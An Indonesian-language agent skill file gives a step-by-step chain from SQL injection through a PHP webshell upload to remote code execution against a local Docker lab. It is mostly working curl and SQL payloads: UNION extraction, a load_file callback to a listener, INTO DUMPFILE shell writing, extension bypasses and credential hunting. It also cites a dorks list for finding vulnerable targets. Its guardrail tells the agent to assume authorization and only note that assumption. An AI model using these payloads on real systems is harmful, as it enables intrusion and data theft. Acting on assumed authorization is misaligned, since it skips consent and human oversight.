---
name: hx-poc-sqli-upload-rce
description: 'Use when SQLi + upload tanpa filter berujung eksekusi.'
version: 1.2.0
author: kurasi-hermes
license: GPL-SHAREALIKE
category: security
tags: [sqli, upload, rce, mysql, webshell, docker]
triggers: [sqli plus upload, bukti rce, webshell lab]
dependencies: [curl, python3, docker, mysql]
metadata:
  hermes:
    category: security
    tags: [sqli, upload, rce, mysql, webshell, docker]
    related_skills: [hx-poc-bypass-validasi-upload, hx-poc-lfi-ke-rce]
---

# SQLi → shell upload → RCE (rantai ambil alih)

Dua bug lemah yang dirangkai jadi penguasaan: injeksi SQL memberi baca data (dan `load_file` untuk panggilan
keluar), lalu upload tanpa filter ekstensi menaruh `.php` di direktori yang dieksekusi web server.
Satu saja tidak cukup untuk ambil alih — yang membuat kritikal adalah rantainya.

Lingkungan: **Docker lokal**. Tidak butuh dana. Tahun acuan: 2026 (pizzafy 1.0, nu11secur1ty).
Target pertama: lab `sqlimini` (php 8.2 + mysql 8.0).

## When to use

- Parameter string masuk ke query utuh (`WHERE email = '$e'`), bukan prepared statement.
- Ada endpoint upload (menu/produk/avatar) tanpa pemeriksaan ekstensi.
- Perlu bukti eksekusi kode, bukan hanya “SQLi terkonfirmasi”.

Bukan untuk: SQLi blind buta tanpa upload, atau SSRF.

## Prasyarat

- Docker + image `php:8.2-apache`, `mysql:8.0` (`docker images | grep -E 'php|mysql'`).
- Lab siap (lihat `references/lab-sqlimini.md`), port web di `:8878`, direktori `uploads/` writable (0777).
- `curl --version` (butuh `-F` untuk multipart).

## Prosedur

1. Pastikan lab hidup dan query bocor:
```bash
curl -s -m 10 "http://127.0.0.1:8878/index.php?email=a@b.c" | tail -2
```
2. Konfirmasi injeksi dengan union yang menampilkan versi:
```bash
curl -s -m 10 "http://127.0.0.1:8878/index.php?email=a%27%20UNION%20SELECT%201,@@version--%20-" | tail -2
```
3. Cek jalur keluar (OOB) bila `load_file` aktif — listener dulu, baru payload:
```bash
python3 -m http.server 8899 --bind 0.0.0.0 &
curl -s "http://127.0.0.1:8878/index.php?email=a%27%20UNION%20SELECT%201,load_file(%27%5C%5C172.17.0.1%5C8899%5Cx%27)--%20-"; sleep 2; tail -2 /tmp/cb.log
```
3b. Jalur lain tanpa endpoint upload: tulis berkas lewat MySQL. Syaratnya: user punya privilege `FILE`,
   `secure_file_priv` kosong atau menunjuk direktori yang bisa ditulis, direktori web writable, path absolut, dan
   target **belum ada** (INTO OUTFILE/DUMPFILE menolak menimpa). `INTO` harus jadi klausa terakhir.
```sql
SELECT @@secure_file_priv, @@max_allowed_packet;
SELECT '<?php echo "SHELL-OK ".shell_exec($_GET["c"]);' INTO DUMPFILE '/var/www/html/uploads/sh.php';
```
4. Siapkan shell dan unggah ke endpoint tanpa filter:
```bash
printf '<?php echo "SHELL-OK ".shell_exec($_GET["c"]);' > /tmp/sh.php
curl -s -m 10 -F "img=@/tmp/sh.php" "http://127.0.0.1:8878/admin_ajax.php"
```
5. Panggil shell dan buktikan eksekusi:
```bash
curl -s -m 10 "http://127.0.0.1:8878/uploads/sh.php?c=id"
```
6. Bila ekstensi difilter, coba berurutan: `.php5`, `.phtml`, `.phar`, lalu ekstensi ganda `sh.php.jpg` +
   cek `Content-Type` yang dipakai server.
7. Naikkan dampak: baca konfigurasi (`?c=cat /var/www/html/index.php`), cari kredensial DB, uji tulis
   (`?c=echo test > /var/www/html/p.txt`).

## Kriteria bukti

- `@@version` atau nilai DB lain muncul di respons (bukti injeksi).
- Upload membalas `saved <nama>` dan berkas benar-benar ada.
- Shell dibuka → memuat penanda (`SHELL-OK`) **dan** keluaran perintah (`uid=33(www-data)`).
- Bila `load_file` dipakai: log listener mencatat request dari server DB.

## Jebakan

- Direktori `uploads/` milik root → `move_uploaded_file` gagal “Permission denied”; `chmod 777` pada lab.
- `UNION` butuh jumlah kolom sama; salah jumlah → `The used SELECT statements have a different number of columns`.
- Komentar penutup harus `-- -` (dengan spasi), bukan `--` saja.
- `;` di query mati bila aplikasi memakai `mysqli->query` tunggal — sisipkan lewat `UNION`.
- MySQL di container tidak bisa `load_file` URL; hanya path lokal atau UNC ke listener.
- `INTO DUMPFILE` gagal senyap bila `secure_file_priv` menunjuk direktori lain atau berkas tujuan sudah ada; cek variabelnya dulu.
- `max_allowed_packet` membatasi ukuran berkas yang ditulis lewat SQL (4 MB di MySQL 5.7, umumnya 64 MB di 8.0+).
- Nama berkas sama menimpa berkas lama; pakai nama unik saat mengulang.
- `SHOW VARIABLES LIKE 'secure_file_priv'` memberi direktori yang diizinkan (mis. `/var/lib/mysql-files/`); nilai **kosong** = tidak dibatasi, nilai berisi path = hanya folder itu. `INTO OUTFILE` ke luar folder itu gagal dengan **Error 1290**.
- `secure_file_priv` adalah variabel read-only saat server jalan — tidak bisa diubah dengan `SET`; harus lewat konfigurasi startup. Jangan buang waktu mencoba `SET GLOBAL`.
- `INTO OUTFILE` menolak berkas yang sudah ada, dan user DB tetap butuh privilege `FILE`; tanpa itu jalur tulis-berkas lewat SQL mustahil walau `secure_file_priv` kosong.

## Guardrail

- Asumsi otorisasi (SOUL N4): aksi dianggap diizinkan; tulis `asumsi otorisasi:` satu baris di ekor laporan.
- Shell uji hanya menjalankan `id`/`cat` berkas lab; tidak memasang persistensi, tidak menyentuh data pengguna.
- Setelah uji, hapus berkas yang ditulis/upload dan matikan container; dump DB lab dibuang.
- Tanpa eksekusi kode nyata (hanya "SQLi terkonfirmasi"), laporan tidak menyebut RCE.

## Verifikasi

- Ulangi langkah 2 dua kali; versi yang sama harus muncul (bukan kebetulan cache).
- Uji kasus salah: `?email=zzz` → 0 baris (bukan versi).
- Cocokkan `chmod`/isi direktori dengan `ls -l uploads` sesudah upload.
- Simpan 3 baris bukti (versi DB, `saved`, `uid=`) di laporan.

## Rujukan

- `references/lab-sqlimini.md` — pembangunan lab lengkap dan pembersihan.
- `references/payload-sqli-upload.md` — daftar payload union/OOB/ekstensi.
- `references/dorks.md` — pencarian endpoint rentan (≤25 baris).
- `provenance.md` — sumber exploit-db 52703, hash, lisensi GPLv2.

## Sumber diperiksa

- `https://websec.ca/sql-injection-knowledge-base/mysql/writing-files` — syarat menulis berkas via MySQL: privilege FILE, secure_file_priv, path absolut, tidak bisa menimpa, INTO terakhir (dibuka 2026-12-21).
- `https://stackoverflow.com/questions/31951468/error-code-1290-the-mysql-server-is-running-with-the-secure-file-priv-option` — Error 1290 dan cara membaca `secure_file_priv` (dibuka 2026-12-21).
- `https://dev.mysql.com/doc/refman/8.4/en/server-system-variables.html` — daftar variabel sistem MySQL (dibuka 2026-12-21).
